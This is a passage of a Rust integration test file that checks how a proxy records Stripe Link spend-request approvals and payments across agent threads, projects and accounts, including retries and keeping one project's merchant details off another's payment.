        let output = checked.await.unwrap().expect("checked")["output"].clone();
        assert_eq!((output["approval_status"].as_str(), output["settled"].as_bool()), (Some("requires_action"), Some(false)), "{output}");
        let approved = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
        let told = tokio::time::timeout(Duration::from_secs(20), link_call_looked_into(&mut w, "retrieve", id, approved, json!({ "id": id, "status": "canceled" }))).await.expect("Link is asked again");
        assert_eq!((told["pill_hold"].as_str(), told.get("pill_auto_resume")), (Some("not_approved"), None), "{told}");
        link_ended(&mut w, &asked);
    }
}

/// What a followed request says that the record did not take on its payment
/// is written there by the next look that says the same.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payment_the_record_did_not_take_is_written_by_the_next_look() {
    let mut w = link_world("integrations-proxy-link-payment-again").await;
    let id = "lsrq_525";
    let step_up = link_step_up(id);
    let (asked, look) = link_followed(&mut w, id).await;
    let action = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
    let busy = AskBusy::action(&w, &asked["pill_outward_id"]);
    link_ran(&mut w, &look, &step_up).await;
    let look = link_looks(&mut w, id, "followed on").await;
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["spec"]["next_action"]["kind"], "ssn_verification", "taken there");
    assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"]), action, "and not here");
    busy.over();
    link_ran(&mut w, &look, &step_up).await;
    wait("its payment says so", QUICK, || link_row(&mut w, "outward_action", &asked["pill_outward_id"])["summary"].as_str().is_some_and(|s| s.contains("requires action")).then_some(()));
}

/// The same of a thread's own calls: the one not taken names the payment all
/// the same, and the next that says so is written.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payment_the_record_did_not_take_is_written_by_the_next_call() {
    let mut w = link_world("integrations-proxy-link-payment-again-call").await;
    let id = "lsrq_526";
    // The hub's own look stays out, so only the thread's calls say anything.
    let (asked, _look) = link_followed(&mut w, id).await;
    let action = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
    let busy = AskBusy::action(&w, &asked["pill_outward_id"]);
    let told = link_call(&mut w, "retrieve", id, link_step_up(id)).await;
    assert_eq!((&told["pill_outward_id"], told["pill_auto_resume"].as_bool()), (&asked["pill_outward_id"], Some(true)), "{told}");
    assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"]), action, "not taken");
    busy.over();
    link_call(&mut w, "retrieve", id, link_step_up(id)).await;
    let row = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
    assert!(row["summary"].as_str().unwrap().contains("requires action"), "{row}");
}

/// A thread's `update` told to print less of a request nobody follows any
/// more: what it is for now is on its ask all the same, by the hub's own look,
/// so Link's yes for that settles it and is not held for other terms. With
/// Link not to be asked, nothing is written, and it is asked after for a while.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_short_word_of_a_link_request_nobody_follows_is_looked_into() {
    let mut w = link_world("integrations-proxy-link-short-unfollowed").await;
    let id = "lsrq_530";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let short = json!({ "id": id, "status": "pending_approval", "amount": 3_000, "currency": "usd" });
    let told = link_call_looked_into(&mut w, "update", id, short, link_pending(id, &json!(3_000), "usd")).await;
    assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"], told["pill_auto_resume"].as_bool(), told.get("pill_hold")), (&asked["pill_ask_id"], &asked["pill_outward_id"], Some(true), None), "{told}");
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["spec"]["amount"], 3_000);
    assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["references"][1], "30.00 USD");
    link_left_alone(&mut w, "followed until its lapse alone").await;
    let told = link_call(&mut w, "retrieve", id, json!({ "id": id, "status": "approved", "amount": 3_000, "currency": "usd" })).await;
    assert_eq!(told.get("pill_hold"), None, "{told}");
    let row = link_row(&mut w, "ask", &asked["pill_ask_id"]);
    assert_eq!((row["state"].as_str(), row["parts"][0]["answer"]["value"]["kind"].as_str()), (Some("answered"), Some("yes")), "{row}");
    assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], "resolved");

    let id = "lsrq_531";
    let asked = link_call(&mut w, "retrieve", id, link_step_up(id)).await;
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let (ask, action) = (link_row(&mut w, "ask", &asked["pill_ask_id"]), link_row(&mut w, "outward_action", &asked["pill_outward_id"]));
    let told = link_call_unseen(&mut w, id, json!({ "id": id, "status": "pending_approval", "amount": 3_000, "currency": "usd" })).await;
    assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"], told["pill_auto_resume"].as_bool(), told.get("pill_hold")), (&asked["pill_ask_id"], &asked["pill_outward_id"], Some(true), None), "{told}");
    assert_eq!((link_row(&mut w, "ask", &asked["pill_ask_id"]), link_row(&mut w, "outward_action", &asked["pill_outward_id"])), (ask, action), "nothing is written");
    let look = link_looks(&mut w, id, "it is asked after past its lapse").await;
    link_ran(&mut w, &look, &json!({ "id": id, "status": "canceled" })).await;
    link_ended(&mut w, &asked);
}

/// The hub's next look at a request whose payment is owed its end, Link
/// printing `unread`, a yes that says not to what: the payment stays open.
async fn link_owed_still(w: &mut World, id: &str, unread: &Value, action: &Value) {
    for _ in 0..2 {
        let look = link_looks(w, id, "its payment is owed its end").await;
        link_ran(w, &look, unread).await;
    }
    let row = wait("its payment says it is not confirmed", QUICK, || Some(link_row(w, "outward_action", action)).filter(|row| row["summary"].as_str().is_some_and(|s| s.contains("not confirmed")) || row["status"] != "open"));
    assert_eq!(row["status"], "open", "{unread}: {row}");
}

/// Link's last word on a request, taken by its ask and not by its payment, on
/// a thread's own call: it is sent again until the payment says so too, with
/// nothing for the thread to wait on, and no late word that it waits ends that,
/// nor a yes whose amount or currency is left out or cannot be read, which is
/// none for its payment. So it is of a request nobody was asked about.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payments_last_word_the_record_did_not_take_of_a_call_is_sent_again() {
    let mut w = link_world("integrations-proxy-link-payment-owed-call").await;
    // A yes found while an end is owed is asked about twice.
    for (id, end, answer, status, looks) in [("lsrq_532", "approved", "yes", "resolved", 2), ("lsrq_533", "expired", "no", "cancelled", 1)] {
        let last = json!({ "id": id, "status": end, "amount": 2_500, "currency": "usd" });
        let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        link_left_alone(&mut w, "its watch ended at its first look").await;
        // Then once more with its ask answered before, and nobody following it.
        for again in [false, true] {
            if again {
                link_reopened(&mut w, &asked["pill_outward_id"]).await;
            }
            let busy = AskBusy::action(&w, &asked["pill_outward_id"]);
            for (word, says) in [("its end", last.clone()), ("a late word", link_pending(id, &json!(2_500), "usd")), ("a short one", json!({ "id": id }))] {
                let told = link_call(&mut w, "retrieve", id, says).await;
                assert_eq!((&told["pill_outward_id"], told.get("pill_auto_resume"), told.get("pill_hold")), (&asked["pill_outward_id"], None, None), "{word}: {told}");
                assert!(told["pill_ask_id"] == asked["pill_ask_id"] || (again && word == "its end"), "{word}: {told}");
                assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], answer, "{word}");
                assert_eq!(link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"], "open", "{word}: not taken");
            }
            busy.over();
            if end == "approved" {
                let unread = if again { json!({ "id": id, "status": end }) } else { json!({ "id": id, "status": end, "amount": "25.00", "currency": "usd" }) };
                link_owed_still(&mut w, id, &unread, &asked["pill_outward_id"]).await;
            }
            // A yes with its currency alone left out is read in its ask's.
            let mut last = last.clone();
            if again {
                last.as_object_mut().unwrap().remove("currency");
            }
            for _ in 0..looks {
                let look = link_looks(&mut w, id, "its payment is owed its end").await;
                link_ran(&mut w, &look, &last).await;
            }
            wait("its payment", QUICK, || (link_row(&mut w, "outward_action", &asked["pill_outward_id"])["status"] == status).then_some(()));
            link_left_alone(&mut w, "nothing more is owed").await;
        }
    }

    let id = "lsrq_534";
    let yes = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    let made = link_call(&mut w, "create", id, json!({ "id": id })).await;
    let busy = AskBusy::action(&w, &made["pill_outward_id"]);
    let told = link_call(&mut w, "retrieve", id, yes.clone()).await;
    assert_eq!((&told["pill_outward_id"], told.get("pill_ask_id"), told.get("pill_auto_resume")), (&made["pill_outward_id"], None, None), "{told}");
    busy.over();
    for unread in [json!({ "id": id, "status": "approved" }), json!({ "id": id, "status": "approved", "amount": "25.00", "currency": "usd" })] {
        link_owed_still(&mut w, id, &unread, &made["pill_outward_id"]).await;
    }
    for _ in 0..2 {
        let look = link_looks(&mut w, id, "its payment is owed its end").await;
        link_ran(&mut w, &look, &yes).await;
    }
    wait("its payment", QUICK, || (link_row(&mut w, "outward_action", &made["pill_outward_id"])["status"] == "resolved").then_some(()));
    link_left_alone(&mut w, "nothing more is owed").await;
}

/// The same found by the hub's own look, and by the member's check, which says
/// that its payment did not take it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payments_last_word_the_record_did_not_take_of_a_look_is_sent_again() {
    let mut w = link_world("integrations-proxy-link-payment-owed-look").await;
    let yes = |id: &str| json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    let owed = async |w: &mut World, id: &str, asked: &Value, busy: AskBusy| {
        let look = link_looks(w, id, "its payment is owed its end").await;
        assert_eq!(link_row(w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");
        assert_eq!(link_row(w, "outward_action", &asked["pill_outward_id"])["status"], "open", "not taken");
        busy.over();
        link_ran(w, &look, &yes(id)).await;
        let look = link_looks(w, id, "a yes found while an end is owed is asked about twice").await;
        link_ran(w, &look, &yes(id)).await;
        wait("its payment", QUICK, || (link_row(w, "outward_action", &asked["pill_outward_id"])["status"] == "resolved").then_some(()));
        link_left_alone(w, "nothing more is owed").await;
    };

    let id = "lsrq_535";
    let (asked, look) = link_followed(&mut w, id).await;
    let busy = AskBusy::action(&w, &asked["pill_outward_id"]);
    link_ran(&mut w, &look, &yes(id)).await;
    owed(&mut w, id, &asked, busy).await;

    let id = "lsrq_536";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let busy = AskBusy::action(&w, &asked["pill_outward_id"]);
    let checked = link_check(&w, asked["pill_ask_id"].as_str().unwrap());
    link_says(&mut w, &yes(id)).await;
    let refused = checked.await.unwrap().expect_err("its payment does not say so");
    assert!(refused.contains("was not kept on its payment"), "{refused}");
    owed(&mut w, id, &asked, busy).await;
}

/// Two threads that pay with Link, each in a project of its own: the world's,
/// with the account `personal`, and another, with `work`. The world's calls
/// are the first's.
async fn link_two_projects(w: &mut World) -> [ThreadId; 2] {
    let work = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Work", "slug": "work", "provider": "payments", "capability_tier": "admin" }));
    w.hub.signed_in(&work);
    let first = link_second_thread(w).await;
    let second = std::mem::replace(&mut w.thread, first.clone());
    for (thread, name) in [(&first, "Project A"), (&second, "Project B")] {
        let project = w.client.created("project.create", json!({ "name": name }));
        w.client.done("thread.move", json!({ "thread": thread, "project": project }));
        w.client.done("integration.set_access", json!({ "place": { "kind": "project", "project": project }, "integration_id": "stripe-link", "all_profiles": true, "max_capability_tier": "standard" }));
    }
    [first, second]
}

/// The same two threads, both in one project that reaches both accounts.
async fn link_one_project(w: &mut World) -> [ThreadId; 2] {
    let work = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Work", "slug": "work", "provider": "payments", "capability_tier": "admin" }));
    w.hub.signed_in(&work);
    let first = link_second_thread(w).await;
    let second = std::mem::replace(&mut w.thread, first.clone());
    let project = w.client.created("project.create", json!({ "name": "Project 1" }));
    for thread in [&first, &second] {
        w.client.done("thread.move", json!({ "thread": thread, "project": project }));
    }
    w.client.done("integration.set_access", json!({ "place": { "kind": "project", "project": project }, "integration_id": "stripe-link", "all_profiles": true, "max_capability_tier": "standard" }));
    [first, second]
}

/// Link's last word on one project's request, brought by another project's
/// thread: the ask is settled, and so is its payment, as the thread that asked
/// would say it: nothing of the other's account is written there, and the other
/// is not told which payment it is. So it is of a request the member denied,
/// and of what a follow that the other's call reached finds.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn another_projects_thread_settles_a_link_payment_and_tells_it_nothing_of_its_own() {
    let mut w = link_world("integrations-proxy-link-payment-across").await;
    let [first, second] = link_two_projects(&mut w).await;
    let kept = |w: &mut World, before: &Value, status: &str, why: &str| {
        let action = wait(why, QUICK, || Some(link_row(w, "outward_action", &before["id"])).filter(|row| row["status"] == status));
        assert_eq!((&action["references"], &action["counterparty"], &action["project"]), (&before["references"], &before["counterparty"], &before["project"]), "{why}: {action}");
    };
    for (id, end, answer, status) in [("lsrq_537", "approved", "yes", "resolved"), ("lsrq_538", "canceled", "no", "cancelled")] {
        w.thread = first.clone();
        let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        let before = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
        assert!(before["references"].to_string().contains("Link account Personal"), "{before}");
        link_left_alone(&mut w, "its watch ended at its first look").await;
        w.thread = second.clone();
        let told = link_call_with(&mut w, "work", "retrieve", id, json!({ "id": id, "status": end, "amount": 2_500, "currency": "usd" })).await;
        assert_eq!((&told["pill_ask_id"], told.get("pill_outward_id"), told.get("pill_auto_resume")), (&asked["pill_ask_id"], None, None), "{told}");
        assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], answer);
        kept(&mut w, &before, status, end);
        // Its own thread is told of it still.
        w.thread = first.clone();
        let told = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        assert_eq!(told["pill_outward_id"], asked["pill_outward_id"], "{told}");
        // And with its ask answered before.
        if end == "approved" {
            link_reopened(&mut w, &asked["pill_outward_id"]).await;
            w.thread = second.clone();
            let told = link_call_with(&mut w, "work", "retrieve", id, json!({ "id": id, "status": end, "amount": 2_500, "currency": "usd" })).await;
            assert_eq!(told.get("pill_outward_id"), None, "{told}");
            kept(&mut w, &before, status, "its end, told again");
            w.thread = first.clone();
        }
    }

    let id = "lsrq_539";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let before = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_deny(&mut w, &asked["pill_ask_id"], id, &[Value::Null, Value::Null]).await;
    wait("what came of the no", QUICK, || link_row(&mut w, "outward_action", &before["id"])["summary"].as_str().is_some_and(|s| s.contains("not confirmed")).then_some(()));
    w.thread = second.clone();
    let told = link_call_with(&mut w, "work", "cancel", id, json!({ "id": id, "status": "canceled" })).await;
    assert_eq!(told.get("pill_outward_id"), None, "{told}");
    kept(&mut w, &before, "cancelled", "denied, and cancelled by the other");

    let id = "lsrq_540";
    w.thread = first;
    let (asked, look) = link_followed(&mut w, id).await;
    let before = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
    w.thread = second;
    let mut pending = link_pending(id, &json!(2_500), "usd");
    pending.as_object_mut().unwrap().remove("expires_at");
    let told = link_call_with(&mut w, "work", "retrieve", id, pending).await;
    assert_eq!((told.get("pill_outward_id"), told["pill_auto_resume"].as_bool()), (None, Some(false)), "{told}");
    link_ran(&mut w, &look, &link_step_up(id)).await;
    wait("its payment says so", QUICK, || link_row(&mut w, "outward_action", &before["id"])["summary"].as_str().is_some_and(|s| s.contains("requires action")).then_some(()));
    kept(&mut w, &before, "open", "the hub's look, with the other's account");
}

/// The payments kept of request `id`.
fn link_payments(w: &mut World, id: &str) -> Vec<Value> {
    let rows = w.client.get("rows", json!({ "kind": "outward_action" }));
    rows.as_array().unwrap().iter().map(|r| r["row"].clone()).filter(|row| row["references"][0] == id).collect()
}

/// Link's last word on one project's request, brought by a thread of another
/// that has a payment of its own for it, or makes one as there is none, and
/// not taken by the record: it is sent again as that thread's, with its account,
/// whoever's ask is followed. The one that asked is given no payment.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_payment_of_the_calling_threads_own_is_sent_again_as_its_own() {
    let mut w = link_world("integrations-proxy-link-payment-own-owed").await;
    let [first, second] = link_two_projects(&mut w).await;
    let yes = |id: &str| json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    let settled = |w: &mut World, id: &str| {
        let action = wait("its payment", QUICK, || link_payments(w, id).into_iter().find(|row| row["status"] == "resolved"));
        assert!(action["thread"] == json!(second) && action["references"].to_string().contains("Link account Work"), "{action}");
        assert_eq!(link_payments(w, id).len(), 1, "none for the thread that asked");
        action
    };
    for (id, followed) in [("lsrq_544", false), ("lsrq_545", true)] {
        w.thread = second.clone();
        let recorded = w.call("outward_record", json!({ "kind": "payment", "counterparty": "Example Shop", "references": [id], "summary": "B's own words" })).await;
        assert!(w.result(&recorded).await.error.is_none());
        let own = link_payments(&mut w, id).remove(0);
        w.thread = first.clone();
        let (asked, look) = if followed {
            let (asked, look) = link_followed(&mut w, id).await;
            (asked, Some(look))
        } else {
            let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
            link_left_alone(&mut w, "its watch ended at its first look").await;
            (asked, None)
        };
        assert_eq!(asked.get("pill_outward_id"), None, "{asked}");

        w.thread = second.clone();
        let busy = AskBusy::action(&w, &own["id"]);
        let told = link_call_with(&mut w, "work", "retrieve", id, yes(id)).await;
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (&asked["pill_ask_id"], &own["id"]), "{told}");
        assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");
        assert_eq!(link_row(&mut w, "outward_action", &own["id"])["status"], "open", "not taken");
        busy.over();
        // A yes found while an end is owed is asked about twice.
        let mut looks = 2;
        if let Some(look) = look {
            link_ran(&mut w, &look, &yes(id)).await;
            looks -= 1;
        }
        for _ in 0..looks {
            let look = link_looks(&mut w, id, "its payment is owed its end").await;
            link_ran(&mut w, &look, &yes(id)).await;
        }
        assert_eq!(settled(&mut w, id)["id"], own["id"]);
        link_left_alone(&mut w, "nothing more is owed").await;
    }

    let id = "lsrq_546";
    w.thread = first;
    let busy = AskBusy::actions(&w);
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    assert!(asked["pill_ask_id"].is_string() && asked.get("pill_outward_id").is_none(), "{asked}");
    link_left_alone(&mut w, "its watch ended at its first look").await;
    w.thread = second.clone();
    let told = link_call_with(&mut w, "work", "retrieve", id, yes(id)).await;
    assert_eq!((&told["pill_ask_id"], told.get("pill_outward_id")), (&asked["pill_ask_id"], None), "{told}");
    assert!(link_payments(&mut w, id).is_empty(), "not taken");
    busy.over();
    for _ in 0..2 {
        let look = link_looks(&mut w, id, "its payment is owed its end").await;
        link_ran(&mut w, &look, &yes(id)).await;
    }
    settled(&mut w, id);
    link_left_alone(&mut w, "nothing more is owed").await;
}

/// A payment owed its last word is another project's than the ask, whose own
/// thread brings word in between that the request waits: the record refuses it
/// that payment for good, and it is sent again all the same as the thread's
/// whose it is, with its account and its own name for the merchant.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_thread_refused_a_link_payment_never_takes_it_from_the_one_it_is_owed_to() {
    let mut w = link_world("integrations-proxy-link-payment-owed-refused").await;
    let [first, second] = link_two_projects(&mut w).await;
    let id = "lsrq_570";
    w.thread = second.clone();
    let recorded = w.call("outward_record", json!({ "kind": "payment", "counterparty": "B's own shop", "references": [id], "summary": "B's own words" })).await;
    assert!(w.result(&recorded).await.error.is_none());
    let own = link_payments(&mut w, id).remove(0);
    w.thread = first.clone();
    let (asked, look) = link_followed(&mut w, id).await;
    assert_eq!(asked.get("pill_outward_id"), None, "{asked}");

    // Final for its payment, though its ask waits on.
    w.thread = second.clone();
    let busy = AskBusy::action(&w, &own["id"]);
    let told = link_call_with(&mut w, "work", "retrieve", id, json!({ "id": id, "status": "submitted", "amount": 2_500, "currency": "usd" })).await;
    assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (&asked["pill_ask_id"], &own["id"]), "{told}");
    w.thread = first;
    let mut pending = link_pending(id, &json!(2_500), "usd");
    pending.as_object_mut().unwrap().remove("expires_at");
    let told = link_call(&mut w, "retrieve", id, pending).await;
    assert_eq!((&told["pill_ask_id"], told.get("pill_outward_id")), (&asked["pill_ask_id"], None), "{told}");
    assert_eq!(link_row(&mut w, "outward_action", &own["id"]), own, "not taken");
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["state"], "open");
    busy.over();

    // A yes found while an end is owed is asked about twice.
    let yes = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    link_ran(&mut w, &look, &yes).await;
    let look = link_looks(&mut w, id, "its payment is owed its end").await;
    link_ran(&mut w, &look, &yes).await;
    let paid = wait("its payment", QUICK, || link_payments(&mut w, id).into_iter().find(|row| row["status"] == "resolved"));
    assert_eq!((&paid["id"], &paid["thread"], &paid["counterparty"]), (&own["id"], &json!(second), &json!("B's own shop")), "{paid}");
    assert!(paid["references"].to_string().contains("Link account Work"), "{paid}");
    assert_eq!(link_payments(&mut w, id).len(), 1, "none for the thread that asked");
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");
    link_left_alone(&mut w, "nothing more is owed").await;
}

/// The same, the thread that asked bringing the request's end while the record
/// takes no write at all: it is not known from that whether it may write the
/// payment, which stays owed as the thread's whose it is.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_thread_whose_word_the_record_could_not_weigh_never_takes_a_link_payment_owed_to_another() {
    let mut w = link_world("integrations-proxy-link-payment-owed-held").await;
    let [first, second] = link_two_projects(&mut w).await;
    let id = "lsrq_573";
    w.thread = second.clone();
    let recorded = w.call("outward_record", json!({ "kind": "payment", "counterparty": "B's own shop", "references": [id], "summary": "B's own words" })).await;
    assert!(w.result(&recorded).await.error.is_none());
    let own = link_payments(&mut w, id).remove(0);
    w.thread = first.clone();
    let (asked, look) = link_followed(&mut w, id).await;

    // The ask is answered, and its payment is owed its end as the second's.
    let yes = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    w.thread = second.clone();
    let busy = AskBusy::action(&w, &own["id"]);
    let told = link_call_with(&mut w, "work", "retrieve", id, yes.clone()).await;
    assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (&asked["pill_ask_id"], &own["id"]), "{told}");
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["parts"][0]["answer"]["value"]["kind"], "yes");

    // A yes told while an end is owed is looked into: the record is held from
    // then until the thread is answered.
    w.thread = first;
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "retrieve", id, "--format", "json"] })).await;
    w.studio_runs_for(&call, &json!([yes]).to_string()).await;
    let again = link_looks(&mut w, id, "the call's yes is looked into").await;
    let held = RecordHeld::of(&w);
    link_ran(&mut w, &again, &yes).await;
    let told: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    held.over();
    assert_eq!((&told["pill_ask_id"], told.get("pill_outward_id")), (&asked["pill_ask_id"], None), "{told}");
    assert_eq!(link_row(&mut w, "outward_action", &own["id"]), own, "not taken");
    busy.over();

    link_ran(&mut w, &look, &yes).await;
    let look = link_looks(&mut w, id, "its payment is owed its end").await;
    link_ran(&mut w, &look, &yes).await;
    let paid = wait("its payment", QUICK, || link_payments(&mut w, id).into_iter().find(|row| row["status"] == "resolved"));
    assert_eq!((&paid["id"], &paid["thread"], &paid["counterparty"]), (&own["id"], &json!(second), &json!("B's own shop")), "{paid}");
    assert!(paid["references"].to_string().contains("Link account Work"), "{paid}");
    assert_eq!(link_payments(&mut w, id).len(), 1, "none for the thread that asked");
    link_left_alone(&mut w, "nothing more is owed").await;
}

/// The merchant another thread's word gives a request, printed short or whole,
/// in the same project or another, is none for the payment it did not make:
/// what is said of that later with no merchant goes on with its own thread's.
/// Nor is the merchant or the card the hub's own look prints, while it asks
/// with that other's account, though its own thread called since it asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_merchant_another_threads_link_call_names_is_never_put_on_the_payment() {
    // All that was put there, each with what brought it.
    let put = std::cell::RefCell::new(Vec::<String>::new());
    for (id, across) in [("lsrq_571", false), ("lsrq_572", true)] {
        let mut w = link_world(if across { "integrations-proxy-link-merchant-across" } else { "integrations-proxy-link-merchant-beside" }).await;
        let [first, second] = if across {
            link_two_projects(&mut w).await
        } else {
            let work = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Work", "slug": "work", "provider": "payments", "capability_tier": "admin" }));
            w.hub.signed_in(&work);
            [link_second_thread(&mut w).await, w.thread.clone()]
        };
        w.thread = first.clone();
        let (asked, look) = link_followed(&mut w, id).await;
        let before = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
        assert!(before["counterparty"] == "Example Shop" && before["references"].to_string().contains("Link account Personal"), "{before}");
        let kept = |w: &mut World, says: &str, why: &str| {
            let action = wait(says, QUICK, || Some(link_row(w, "outward_action", &before["id"])).filter(|row| row["summary"].as_str().is_some_and(|s| s.contains(says))));
            assert_eq!((&action["id"], &action["thread"]), (&before["id"], &json!(first)), "{id}: {action}");
            if (&action["references"], &action["counterparty"]) != (&before["references"], &before["counterparty"]) {
                put.borrow_mut().push(format!("{id}, {why}: {} {}", action["counterparty"], action["references"]));
            }
            action["summary"].as_str().unwrap().to_owned()
        };
        // As Link says it with no merchant.
        let says = |status: &str| {
            let mut printed = link_step_up(id);
            printed["status"] = json!(status);
            for left_out in ["merchant_name", "expires_at"] {
                printed.as_object_mut().unwrap().remove(left_out);
            }
            printed
        };
        // As the hub's own look with the other's account finds it.
        let theirs = |status: &str, merchant: Option<&str>| {
            let mut printed = says(status);
            printed["payment_method_id"] = json!("csmrpd_work_other");
            printed["approval_url"] = json!("https://app.link.com/approve/another");
            if let Some(name) = merchant {
                printed["merchant_name"] = json!(name);
            }
            printed
        };
        let asked_with = |order: &IntegrationOrder| match &order.op {
            IntegrationOp::Exec { run, .. } => run.profile.clone(),
            other => panic!("{other:?}"),
        };

        w.thread = second.clone();
        let short = json!({ "id": id, "status": "pending_approval", "merchant_name": "Another Shop" });
        let told = link_call_with(&mut w, "work", "retrieve", id, short).await;
        assert_eq!(told["pill_ask_id"], asked["pill_ask_id"], "{told}");
        link_ran(&mut w, &look, &says("requires_action")).await;
        kept(&mut w, "requires action", "a look sent out before the other's short word");
        for (status, stands, merchant, why) in [("pending_approval", "pending approval", None, "a look's other card"), ("requires_action", "requires action", Some("Another Shop"), "a look's other merchant")] {
            let look = link_looks(&mut w, id, "it is followed on").await;
            assert_eq!(asked_with(&look), "work", "with the other's account");
            link_ran(&mut w, &look, &theirs(status, merchant)).await;
            let summary = kept(&mut w, stands, why);
            if summary.contains("Another Shop") {
                put.borrow_mut().push(format!("{id}, {why}: {summary}"));
            }
        }

        // Told whole, then by the thread whose payment it is, and by a look
        // sent out with the other's account before that.
        let look = link_looks(&mut w, id, "it is followed on").await;
        assert_eq!(asked_with(&look), "work", "with the other's account");
        let mut whole = says("pending_approval");
        whole["merchant_name"] = json!("Another Shop");
        link_call_with(&mut w, "work", "retrieve", id, whole).await;
        kept(&mut w, "pending approval", "the other's whole word");
        w.thread = first.clone();
        link_call(&mut w, "retrieve", id, says("requires_action")).await;
        kept(&mut w, "requires action", "its own thread's word");
        link_ran(&mut w, &look, &theirs("expired", Some("Another Shop"))).await;
        kept(&mut w, "expired", "a look from before its own thread's word");
    }
    let put = put.into_inner();
    assert!(put.is_empty(), "{put:#?}");
}

/// A thread pays with one account, and asks after the request with another of
/// its own, to print less: the merchant named there is none for its payment,
/// neither while the hub asks with that account nor once the thread is back
/// with the one it paid with, and neither says who the merchant is.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_merchant_a_threads_other_link_account_names_is_never_put_on_its_payment() {
    let mut w = link_world("integrations-proxy-link-merchant-other-account").await;
    let work = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Work", "slug": "work", "provider": "payments", "capability_tier": "admin" }));
    w.hub.signed_in(&work);
    let id = "lsrq_574";
    let (asked, look) = link_followed(&mut w, id).await;
    let before = link_row(&mut w, "outward_action", &asked["pill_outward_id"]);
    assert!(before["counterparty"] == "Example Shop" && before["references"].to_string().contains("Link account Personal"), "{before}");
    // All that was put there, each with what brought it.
    let mut put = Vec::<String>::new();
    let mut kept = |w: &mut World, says: &str, why: &str| {
        let action = wait(says, QUICK, || Some(link_row(w, "outward_action", &before["id"])).filter(|row| row["summary"].as_str().is_some_and(|s| s.contains(says))));
        let its_own = (&action["references"], &action["counterparty"]) == (&before["references"], &before["counterparty"]);
        if !its_own || !action["summary"].as_str().unwrap().ends_with(", Example Shop") {
            put.push(format!("{why}: {} {} {}", action["summary"], action["counterparty"], action["references"]));
        }
    };
    // As Link says it whole, but with no merchant.
    let says = |status: &str| {
        let mut printed = link_step_up(id);
        printed["status"] = json!(status);
        for left_out in ["merchant_name", "expires_at"] {
            printed.as_object_mut().unwrap().remove(left_out);
        }
        printed
    };
    let asked_with = |order: &IntegrationOrder| match &order.op {
        IntegrationOp::Exec { run, .. } => run.profile.clone(),
        other => panic!("{other:?}"),
    };

    let short = json!({ "id": id, "status": "pending_approval", "merchant_name": "Another Shop" });
    let told = link_call_with(&mut w, "work", "retrieve", id, short).await;
